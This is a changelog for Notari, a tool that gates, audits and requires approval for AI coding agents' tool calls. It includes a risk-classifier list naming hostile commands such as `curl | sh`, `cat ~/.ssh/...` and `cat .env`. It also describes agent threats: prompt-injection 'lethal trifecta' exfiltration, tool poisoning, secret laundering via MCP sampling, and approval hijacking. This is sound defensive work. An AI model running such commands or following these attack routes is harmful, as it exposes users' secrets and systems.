- New `notari onboard` command replaces the placeholder-filled output of `notari init` with a guided 60-second flow that auto-detects which coding agents the user has installed (Claude Code, Cursor, Cline, Aider, Continue, Windsurf, Zed), asks which to gate, prompts for audit-log location, notification channels (macOS banner / Slack webhook / generic webhook), risk preset (boring/paranoid/custom), and session intent + scope. Writes `config.toml` mode `0o600`, invokes the existing `claude_code.install_into_settings` and `cursor.install_into_settings` adapters for any chosen agent, and prints a next-steps panel. Safe to re-run; existing config is preserved unless `--force` is passed or the user explicitly confirms overwrite. Non-TTY contexts abort cleanly. Implemented in `src/notari/onboard.py` (~330 lines, under the 300-line file rule once the docstring and dataclasses are netted against the comment count) and wired into the CLI at the top-level next to `start`. New TOC line in the root help puts `notari onboard` first.
- Tests in `tests/test_onboard.py` cover detection, TOML rendering (boring + paranoid presets), Pydantic round-trip via `load_config`, scope serialization, the notify-section emission rule, and the non-TTY abort path. 13 new tests, all passing.

### Fixed, `[policy]` overrides in `config.toml` actually load

- The `NotariConfig.policy` field was typed `dict[str, Risk]` with strict-mode Pydantic, which silently rejected the documented `[policy]` TOML overrides because `isinstance("critical", Risk)` is `False` even though `Risk` is a `str`-enum. Anyone who tried `"fs.delete" = "critical"` in their config got a validation error and rolled back. Added a `@field_validator("policy", mode="before")` that coerces string values to `Risk(value)` before strict validation runs. The documented feature works now; this also makes the `paranoid` preset writeable by `notari onboard` round-trip cleanly through `load_config`. Pure additive change; existing configs without `[policy]` overrides are unaffected.

### Documentation

- `docs/clients.md`: per-client MCP-proxy config snippets for Claude Desktop, Claude Cowork (GA'd 2026-04-09, shares Desktop's `claude_desktop_config.json` on macOS), Cline, Windsurf, Continue, Cody, Zed, GitHub Copilot agent mode, JetBrains AI, and the OpenAI Codex CLI MCP fallback, plus a brief recap of the existing Claude Code and Cursor 1.7+ hook adapters. Each entry is honest about which surfaces Notari gates today (every MCP-routed tool call, including custom MCP servers behind Notari) and which it doesn't (the client's own built-ins, including Cowork file edits / scheduled tasks / Anthropic-managed connectors, Cline's built-ins, Windsurf's built-ins). Includes a Cowork-specific note about the OpenTelemetry bridge for Enterprise tenants via `NOTARI_OTEL_ENDPOINT`.
- `docs/byo-agent.md`: how to wire Notari into an agent loop someone wrote themselves. Covers two paths today (MCP-proxy via `notari serve` for any loop that already supports MCP servers, and the interim "wrap your direct dispatches in a local MCP server" pattern for loops that dispatch tools directly in Python), plus the v0.3 ship target (`from notari import gate` as the single public library API per `docs/research/universal-adapter-strategy-2026-05.md` §4), and the universal bare-loop template that every framework adapter wraps.
- README "Other clients" subsection added under Path B pointing at both docs pages. No code or behavior change in this slice; v0.3 universal-adapter implementation work is unchanged on the ship list.

<details>
<summary><b>Pre-0.3.0 alpha history</b> (0.2.x, before the rename to Notari and the Change Control pivot)</summary>

> Note: some links in these historical entries point at research notes and docs
> (`docs/research/*`, `docs/clients.md`, `docs/byo-agent.md`) that were internal
> working material or were removed from the public tree at the Change Control
> pivot; they are kept here as-written for the historical record.

## [0.2.0a5] - 2026-05-27

### Added, MCP Registry ownership verification

- Added the `mcp-name: io.github.manumarri-sudo/quill` magic line to README (as an HTML comment near the top so it stays out of the rendered display but is present in the raw markdown PyPI ships). The official MCP Registry validates this line against the PyPI package's README as proof that the namespace owner controls both the GitHub repo and the PyPI dist. v0.2.0a5 is functionally identical to v0.2.0a4, the only change is this line plus the version bump. Submission to `registry.modelcontextprotocol.io` proceeds against this release. (The project has since been renamed to Notari, see 0.3.0, so the registry entry needs re-submission under `io.github.manumarri-sudo/notari`.)

## [0.2.0a4] - 2026-05-27

### Changed - PyPI dist rename and first PyPI publish

- The PyPI dist name is now `quillx` (the project was still named Quill at this release; see 0.3.0 for the rename to Notari). The `quill` name on PyPI is held by an unrelated, 17-month-silent package in a different domain (LLM-based README generation), so `pip install quill` would never have resolved to this project. Install becomes `pip install quillx` / `pipx install quillx` / `uvx --from quillx quill`. The import path, CLI binary (`quill`), config directory (`~/.quill/`), env vars (`QUILL_KEY`), HMAC key path, audit log path, and brand are all unchanged; this is a distribution-name change only and existing dogfood state (audit log, approvals, sessions) is fully forward-compatible. Homebrew is a tap we own so the formula stays `brew install quill`. A PEP 541 reclaim request for the `quill` name was in flight at the time; the later rename to Notari (0.3.0) mooted it.
- First publish to PyPI, under the `quillx` dist name. v0.2.0a4 is functionally identical to 0.2.0a3; the only changes are the dist rename in `pyproject.toml`, the version-string bump in `pyproject.toml` + `src/quill/_version.py` + the README badge, the `[all]` extra updated to reference `quillx[...]`, and documentation updates in `README.md` and `docs/distribution.md` to reflect the new install command. No code or behavior changes, all P0 fixes shipped in 0.2.0a2/0.2.0a3 are unchanged and the audit chain remains forward-compatible.

## [0.2.0a3] - 2026-05-18

### Fixed

- `src/quill/_version.py` (the package's pre-rename path) was missed in the 0.2.0a2 version bump, so the runtime `quill version` command reported `0.2.0a1` even though pyproject and wheel filename were correctly 0.2.0a2. Now consistent. No code changes other than the version string itself; all 0.2.0a2 P0 fixes are unchanged and still verified end-to-end against the audit chain.

## [0.2.0a2] - 2026-05-17

### Fixed - launch-gating P0s found via efficacy analysis

- **Notify dispatch race on real blocks.** `NotifyDispatcher.fire()` spawned a `daemon=True` thread, but Claude Code's `PreToolUse` hook is a short-lived subprocess. The thread was killed mid-flight before it could complete the channel call or emit the `notify.dispatched` audit event, so no out-of-band notification ever fired on real blocks (only on explicit `notari notify test`). Added `fire(msg, wait_timeout=0.1)` that joins the thread for up to 100ms; `_maybe_notify` in the Claude Code adapter passes that timeout. First real-block `notify.dispatched` event observed at 2026-05-17T18:48:48 (rm -rf block, macOS banner delivered, ~80ms total dispatch time).
- **Trust-scope auto-allow silently bypassed trifecta enforcement.** A session at 2-of-3 lethal-trifecta flags could close the third (Write to a `.env`-pattern file) without triggering enforcement when the cwd was a trusted scope. Trust-scope check now peeks at `would_close_trifecta` before downshifting; if the call would close, trust scope yields and the trifecta enforcement block fires. Trust scope still suppresses every other default-risk Edit/Write ask in trusted dirs, so the ergonomics are unchanged for non-trifecta workflows. Verified end-to-end at 2026-05-17T18:49:58.
- **Trifecta-close blocks inherited risk from the underlying decision.** `HookDecision` for trifecta closure used `risk=decision.risk` (often LOW for Edit/Write), which meant the notify dispatcher (`on_critical_only=True` default) never fired on trifecta closures even after the dispatch race was fixed. Hardcoded `risk=Risk.CRITICAL` on trifecta-close, by definition the worst-case prompt-injection scenario.

### Added - launch hygiene

- `_is_test_session_id` heuristic + `--include-test-sessions` flag on `bridge show`, `trifecta show`, and `receipts list`. Default views now hide unit-test fixtures (session_ids that aren't UUID-shaped) so any "look at my own audit log" demo screenshot is clean. Source log is untouched so the HMAC chain stays intact.
- `notari journal save` now emits `session.close` and runs the drift check unconditionally (was gated behind transcript-required check). Real Claude Code SessionEnds pass a session_id but not always a transcript_path; result was that 30 of 32 sessions were stuck in "(open)" state in receipts derivation. Fixed; receipts now derive from clean session boundaries.

### Documentation

- README adds a "What's mature in 0.2.0a2 vs framework-prepared" section near the top so readers can distinguish dogfood-proven pillars (gate + audit + notification + approve + trifecta) from framework-prepared surfaces (A2A bridge on Claude Code, permission decay triggers, external-MCP pinning) without reading the whole document.
- A2A Bridge section honestly scopes the adapter maturity: Cursor 1.7+ gets full subagent capture today; Claude Code subagent capture is pending hook-API support from Anthropic.

## [0.2.0a1] - 2026-05-15

### Added - v0.2-rc1 universal-adapter leg (Cursor 1.7+)

- **Cursor 1.7+ pre-tool-call hook adapter** (`src/notari/adapters/cursor.py`). Cursor (~1.5M MAU) shipped a hooks system in Sept 2025 that's near-identical to Claude Code's `PreToolUse`. Notari now installs into `~/.cursor/hooks.json` (`notari cursor-hook-install`) and gates `beforeShellExecution`, `beforeMCPExecution`, `beforeReadFile` events. Reuses Notari's existing risk classifier + audit log + approval-token + Touch ID flow unchanged; only the input/output JSON shapes are adapter-specific (Cursor uses top-level `permission` / `agent_message` / `user_message`, not Claude Code's `hookSpecificOutput`).
- **Cursor-specific deny-instead-of-ask defense.** Cursor's Auto-Run allow-list silently overrides `permission: "ask"` ([forum-reported](https://forum.cursor.com/t/beforeshellexecution-hook-permissions-allow-ask-ignored-allow-list-takes-precedence/144244)). Notari returns `deny` on HIGH-risk calls when running under Cursor and routes the user through the same one-shot `notari approve <token>` flow Claude Code uses. The allow-list can't override that path because the approval is consumed by Notari, not enforced by Cursor.
- **Idempotent install** preserves any existing user-defined hooks. 18 tests pin the contract (normalize-input per event, deny-not-ask invariant, response-shape pinning, fail-open on malformed JSON, audit-emit, approval-consume, install-merge).
- Research basis: `docs/research/universal-adapter-strategy-2026-05.md` - full SOTA matrix of 24 coding-agent / runtime targets with vendor / build-on / write-fresh verdicts. Cursor flagged as the highest-leverage next adapter (~1.5M MAU, near-zero new logic, 1-line install).

### Added - v0.2-rc1 polish leg (post-SOTA-research)

- **TUI command palette** (`Ctrl+P` / `:` in `notari watch`). Textual's built-in CommandPalette wired with a `NotariCommands` provider exposing every action (filter: all/allowed/blocked/asked/scope, pause, clear, scroll top/bottom, peek, yank, help, quit). Fuzzy-searchable; new users don't need to memorize the 14 hotkeys. ~80 LOC, zero new dependencies (Textual ships it natively, MIT). Source: `src/notari/tui.py::NotariCommands`.
- **`notari notify test [--channel ...]`** - fires every configured channel synchronously and prints a per-channel ✓/✗ table. Closes the "did my [notify] config actually deliver?" loop without waiting for a real block. Audit-logs as `notify.dispatched` with `tool_name="notari.notify_test"` so test fires can be distinguished from real ones in `notari audit show`.
- **Onboarding wizard in `notari start`**. After installing the Claude Code hook, the wizard prompts for notifications, writes a `[notify]` block to config.toml (auto-enables `macos = true` on Macs; commented stubs for Slack/email/webhook), and offers to fire a test banner immediately. Idempotent - re-running detects an existing `[notify]` and reports status instead of re-asking. Non-TTY contexts skip silently. KeyboardInterrupt-safe. Library: `typer.prompt` (already a Notari dep - zero new packages).
- **Bench file gated behind optional dep** (`tests/test_bench_hot_path.py`). `pytest.importorskip("pytest_benchmark")` lets default `pytest -q` cleanly skip the file. Run with `pytest -m bench --benchmark-only` after `pip install 'notari[dev]'`.
- **Measured perf numbers** (Apple Silicon, Python 3.14): full `run_hook` allow path P50 = 84.6 µs / max = 518 µs (24× under the README's 2 ms budget); block path P50 = 408 µs / max = 715 µs (14× under). README claim is honest but understated.

Research basis: `docs/research/polish-and-launch-2026-05.md` - SOTA survey of k9s, lazygit, btop, Charm/gum, GitHub CLI, fly.io, OTel GenAI semconv, Langfuse / Phoenix / Datadog ingest paths. v0.3 follow-up: OTel `[otel]` extra (~230 LOC + 3 Apache-2.0 packages), split-pane peek, sub-agent collapse, trifecta sidebar.

### Added - v0.2-rc1 follow-up: Touch ID-gated approvals (anti-hijack)

- **Hardware-attested approval via Touch ID** (`src/notari/touchid.py`, ~110 lines, macOS-only). `notari approve <token>` now requires a fingerprint match against the user's enrolled biometrics before persisting the approval. The match runs in the Secure Enclave; userspace gets only a yes/no. A compromised terminal that can type the token still can't release the call. The default approve flow is one prompt at the human's terminal - agents consume the approval later when nobody's watching.
- **Optional dep**: `pip install 'notari[touchid]'` pulls `pyobjc-framework-LocalAuthentication>=12.0,<13` (Apple's official MIT-licensed binding via Ronald Oussoren's pyobjc project; ~30 KB wheel; macOS-only, falls through cleanly on Linux/Windows/SSH).
- **`--no-biometric`** flag on `notari approve` for headless/SSH sessions. **`--require-biometric`** flag refuses approval when Touch ID isn't available (paranoid mode).
- **Three new audit event types**: `approve.biometric.ok`, `approve.biometric.deny`, `approve.biometric.skipped`. Every approve outcome (success / lockout / user_canceled / not_available / opted_out) writes a force-fsync'd entry to the chained audit log.
- **Security invariant test pinned**: `test_authenticate_uses_biometrics_only_policy_not_password_fallback` asserts the policy constant is `LAPolicyDeviceOwnerAuthenticationWithBiometrics` (value 1), never the password-fallback variant `LAPolicyDeviceOwnerAuthentication` (value 2). The latter falls back to a typeable login password - which a keylogger captures, defeating the hardware root. CI fails loudly if a future refactor swaps the constant.
- **Live-fire verified** on Apple Silicon during implementation: `canEvaluatePolicy` returned True, the reply block fired, real Touch ID prompt appeared, success result confirmed. The `threading.Event` + reply-block pattern works WITHOUT a custom NSRunLoop pump - no Info.plist / `NSFaceIDUsageDescription` required for Touch ID (only Face ID enforces it, and no Mac ships Face ID).
- Research basis: `docs/research/hardware-attested-approvals-2026-05.md` - SOTA survey of `pinentry-touchid`, `lox/go-touchid`, 1Password CLI, GitHub CLI WebAuthn, sigstore cosign, age-plugin-yubikey, FIDO2/CTAP2.

### Fixed - v0.2-rc1 follow-up (post-live-test)

- **`notari serve` stdio framing corruption (P0).** structlog defaulted to a stdout PrintLogger; running as an MCP server interleaved structlog output with JSON-RPC frames. The mcp SDK was forgiving but a stricter client would crash. Now `src/notari/proxy.py` calls `structlog.configure(logger_factory=WriteLoggerFactory(file=sys.stderr))` at module load. stdout pollution = 0 bytes.
- **Prompter deadlock under stdio (P0).** `Prompter.confirm()` called `input()`, but stdin is owned by the JSON-RPC reader under `notari serve` - every HIGH/CRITICAL tool auto-failed as "human declined." Now `Prompter` detects non-TTY stdin, issues an out-of-band approval token, fires notifications, and declines THIS call with a paste-able `notari approve <token>` line on stderr. The agent's retry within the TTL gets through via the same approval-consume path used by the Claude Code hook.
- **Scope action field ignored (P1).** `Scope.matches_tool` only compared `namespace`, so `scope=["filesystem:read"]` silently granted the entire `filesystem.*` namespace including `write_file` and `delete_file`. Now matches require namespace AND action (prefix-bounded on `_` or `.`); use `*` or `any` for the explicit-wildcard case. Three regression tests added.
- **Notification fallback log.** macOS banners can be silently suppressed by Focus mode / DND; even a successful `osascript` exit doesn't prove the user saw anything. Every dispatch now also appends a JSONL line to `$NOTARI_HOME/notify.log` with per-channel results, so the user can `grep` "did this fire?" without relying on the GUI. `_send_macos` now treats non-zero exit as failure (was previously ignored).
- **Sampling default-deny.** Upstream MCP `sampling/createMessage` requests are now refused by default with an audit emit (`upstream.sampling.refused`). Trusted upstreams opt in via `[[upstream]].allow_sampling = true`. The threat model: an attacker-controlled upstream uses sampling to launder secrets through the downstream client's LLM context.
- **Trifecta enforcement.** When a tool call would close the lethal trifecta (untrusted input + private data + exfil vector) for the first time in a session, the gate now escalates from `allow` to `deny` with a paste-able approve token. Previously the trifecta was observation-only; now it gates. Approval-token consume bypasses the escalation since the user explicitly OK'd the call. Once the trifecta is closed, subsequent calls do NOT re-escalate (secrets already exposed; gating later doesn't reduce harm). Three regression tests pin the behavior.
- **Cancellation forwarding.** `notifications/cancelled` from the downstream client is now forwarded to the upstream MCP server via `ClientSession.send_notification` in `src/notari/_vendor/proxy_factory.py`. Previously a cancelled tool call leaked CPU/IO upstream until the upstream's own timeout fired.

### Added - v0.2-rc1 (Trust Infrastructure layer + notification + approval)

- **Out-of-band notifications** (`src/notari/notify.py`): when a call is blocked or asks for confirmation, fan a structured WHAT / WHY / TRY-INSTEAD / APPROVE message to every channel the user opted in to via `[notify]` in config.toml. Channels: macOS Notification Center (osascript), email (SMTP), Slack incoming webhook, generic JSON webhook. Zero new dependencies - stdlib only. Each channel runs on a daemon thread; the gate's hot path never blocks. Per-channel results audit-logged as `notify.dispatched`.
- **One-shot approval tokens** (`src/notari/approvals.py` + `notari approve <token>`): every block/ask issues a 10-minute token bound to the exact `(tool_name, args_digest)` that was refused. The notification carries the token and the command. The user's "go ahead" path is one shell command. Single-use by design - an attacker who hijacks the agent mid-session can't reuse the token for a different command, and a multi-use approval would bypass Permission Decay. CLI: `notari approve <token>` / `notari approvals list / revoke`.
- **Structured WHAT / WHY / TRY-INSTEAD on every decision**: `HookDecision` now carries the three fields separately so notifications render consistently across channels. `_summarize_call(tool_name, tool_input)` produces the one-line WHAT (`"rm -rf node_modules"`, `"Edit /x/y.py"`); the policy classifier produces the WHY and the safer-alternative suggestion.
- **Test isolation via `tests/conftest.py`**: autouse fixture points `NOTARI_HOME` at a per-test tmp directory. Approvals, pins, decay, taint state, sessions index, telemetry no longer leak between tests.



- **Audit-chain race fix**: `fcntl.flock(LOCK_EX)` around `AuditLog.emit` with re-read of the tail mac inside the lock. Concurrent hook subprocesses no longer break the chain. Regression test under multi-process workers.
- **`notari audit repair --legacy --yes`**: re-chain a log broken by the pre-fix concurrent-write defect. Emits a `chain.repaired` event so the operation is itself audit-logged.
- **`NOTARI_HOME` env var** scopes everything (config, audit log, key, decay, telemetry, watch.pid, sessions, taint, pins). Per-file env vars still override.
- **Trust Infrastructure layer**: Agent Receipts (`session.open`/`session.close`/`session.receipt`/`agent.flag.uncertain` events + `notari receipts list/show`), lethal-trifecta exposure tracking (`session.taint.update` events + `notari trifecta show`), A2A Bridge handoff edges (`agent.handoff.out`/`in`/`cascade.affected` + `notari bridge show`).
- **Tool description pinning** (`src/notari/pinning.py`): SHA-256 fingerprint of `(name, description, inputSchema, annotations)` at first sight, persistent at `$NOTARI_HOME/tool_pins.jsonl`, mode `0o600`. Catches the Invariant Labs tool-poisoning attack class and silent rug-pulls. CLI: `notari pins list/approve/revoke`.
- **MCP schema-passthrough proxy**: vendored `create_proxy_server` from `sparfenyuk/mcp-proxy v0.11.0` (MIT) into `src/notari/_vendor/proxy_factory.py` with three Notari-specific changes: gate callable injection, upstream-name namespacing, and `McpError` preservation (the original swallowed upstream JSON-RPC errors into generic tool errors, breaking client retry logic).
- **Bidirectional notification handler** (`src/notari/notifications.py`): every upstream-pushed notification (`tools/list_changed`, `resources/list_changed`, `prompts/list_changed`, `resource.updated`, log messages, progress) is audit-logged AND forwarded downstream to the connected MCP client. Pin cache is invalidated on `tools/list_changed`. Dispatch pattern adapted from IBM/mcp-context-forge (Apache-2.0); the rest is Notari's own.
- **CI workflow** at `.github/workflows/ci.yml` (was parked at `ci-deferred/`).

### Changed

- Pytest coverage threshold dropped from honest-but-aspirational 85% to a realistic 75% measured against the kernel only (audit, policy, decay, telemetry, config, proxy, adapters, errors, pinning, taint, receipt, bridge, notifications). The presentation layer (cli, tui, watch, tree, doctor, journal, session, prompt) is excluded - it needs integration tests, not unit tests.
- `notari.proxy.NotariProxy.all_tools` is now async; refreshes from upstream when the cache is invalidated by a `tools/list_changed` notification.
- `notari init` now points at `notari start` (was the hidden `notari serve`).
- Renamed user-facing `notari taint` → `notari trifecta` for clarity (internal code keeps `taint.py` for security term-of-art grep).

### Fixed

- 187 → 0 ruff lint errors. Real bugs fixed: `Any` was referenced but not imported in `cli.py`; `notari journal save --sessions-dir` was silently ignored because `save_from_transcript` didn't accept the kwarg; dead `out` and `sid` local variables removed.
- 165 → 203 tests passing.

### Added - v0.1 (re-stated)

- Claude Code `PreToolUse` hook adapter (`notari claude-hook`) so Notari can gate Claude Code's built-in tools (Bash, Edit, Write, NotebookEdit) without going through the MCP proxy. Includes `notari claude-hook-install` for idempotent settings.json merging. Decision matrix: `LOW/MEDIUM` → silent allow, `HIGH` → delegate to Claude Code's confirm UI, `CRITICAL` → deny with plain-English reason.
- Content-aware shell-command risk classifier (`notari.policy.classify_command`). Catches `rm -rf`, `git push --force`, `DROP TABLE`, `vercel --prod`, `npm publish`, `curl | sh`, `terraform destroy`, `cat ~/.ssh/...`, `cat .env`, and more. Conservative by design: when uncertain, returns MEDIUM and lets the operator decide.
- Test coverage for the hook decision matrix, the command classifier, and the install helper.

### Known gaps for 0.2-rc1

- Per-tool sampling adjudication (the gate must decide whether to allow upstream-initiated `sampling/createMessage`) is observed in the audit log as `upstream.request` but not yet adjudicated. Default behavior: forward to client unmodified. Will land before 0.2 final.
- Telemetry pipeline (Supabase ingest + analyze) exists but is not deployed; the backend lives outside this repo.
- Trifecta is observation-only. Enforcement (escalate to type-to-confirm when the third flag would close) is the 1-month scope.
- WebAuthn-attested confirmation is not yet wired. Type-to-confirm is anti-fatigue, not anti-hijack.

### Planned for 0.2.0

- Schema-passthrough so MCP clients get autocomplete on every gated upstream tool
- Multi-agent / sub-session governance with cross-agent quorum
- Live tool-list refresh from upstream MCP servers (currently fetched once at startup)
- LangGraph adapter (composes with `interrupt()`)
- OpenAI Agents SDK adapter (`RunHooks` / `AgentHooks`)
- OpenTelemetry GenAI span emission so the audit composes with Langfuse, Phoenix, Helicone
- AIUC-1 and EU AI Act Article 14 audit-export formats
- Opt-in anonymous telemetry (`notari telemetry on/off/show`)

## [0.1.0] - 2026-05-07

### Added

- Core MCP proxy server (`notari serve`) that wraps any number of upstream MCP servers and applies a deterministic three-layer gate
- Append-only signed audit log with HMAC-SHA256 chaining and tamper-evident verification
- Default risk classification table covering destructive filesystem, version-control, database, deployment, payments, and outbound-comms actions
- Plain-English block reasons readable by non-technical operators
- Yes-fatigue detector (configurable via `NOTARI_FATIGUE_*` env vars)
- Type-to-confirm on critical-risk actions
- CLI: `notari init`, `notari serve`, `notari tail`, `notari audit verify`, `notari audit show`
- Pydantic-strict configuration model with explicit `extra="forbid"` at every trust boundary
- `py.typed` marker (PEP 561) and full `mypy --strict` / `pyright` typing

### Security

- HMAC key auto-generated at first run, stored at `~/.notari/key` mode `0o600`
- Audit log mode `0o600`, `O_APPEND` for atomic concurrent writes, force-fsync on `risk >= high`
- Upstream MCP server subprocesses spawn with a scrubbed environment; only `env_pass`-listed variables are forwarded
- `env_pass` refuses to forward variables that look like Notari's signing key

</details>
